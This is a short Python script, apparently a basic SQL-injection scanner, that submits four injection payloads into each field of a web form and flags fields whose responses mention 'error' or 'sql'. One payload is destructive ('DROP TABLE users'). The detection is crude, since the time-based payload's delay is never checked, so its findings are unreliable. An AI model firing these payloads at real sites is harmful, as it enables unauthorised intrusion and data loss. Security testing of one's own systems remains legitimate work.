import requests
from bs4 import BeautifulSoup

# SQL injection payloads for testing
SQLI_PAYLOADS = [
    "' OR 1=1 --",         # Basic Boolean-based SQLi
    "' OR 'a'='a' --",     # Another simple SQLi
    "'; DROP TABLE users; --",  # Example of a destructive payload
    "' AND SLEEP(5) --",   # Time-based SQLi (checks for delay)
]

def test_sqli(form, url):
    results = []
    action = form.get("action")
    method = form.get("method", "get").lower()
    inputs = form.find_all("input")
    data = {}

    # Prepare form data by replacing all inputs with a test string
    for input_tag in inputs:
        name = input_tag.get("name")
        input_type = input_tag.get("type", "text")
        if name and input_type != "submit":
            data[name] = "test"  # Default test value for each input field

    # Test each payload on each input field
    for payload in SQLI_PAYLOADS:
        for key in data.keys():
            test_data = data.copy()
            test_data[key] = payload  # Replace one input with the payload

            try:
                # Send the request based on the form method
                if method == "post":
                    resp = requests.post(url, data=test_data, timeout=5)
                else:
                    resp = requests.get(url, params=test_data, timeout=5)

                # Check for common SQL injection indicators in the response text
                if "error" in resp.text.lower() or "sql" in resp.text.lower():
                    results.append((key, True))  # True indicates vulnerability
                else:
                    results.append((key, False))  # False indicates safe input

            except requests.exceptions.RequestException as e:
                continue  # If request fails, skip to next

    return results
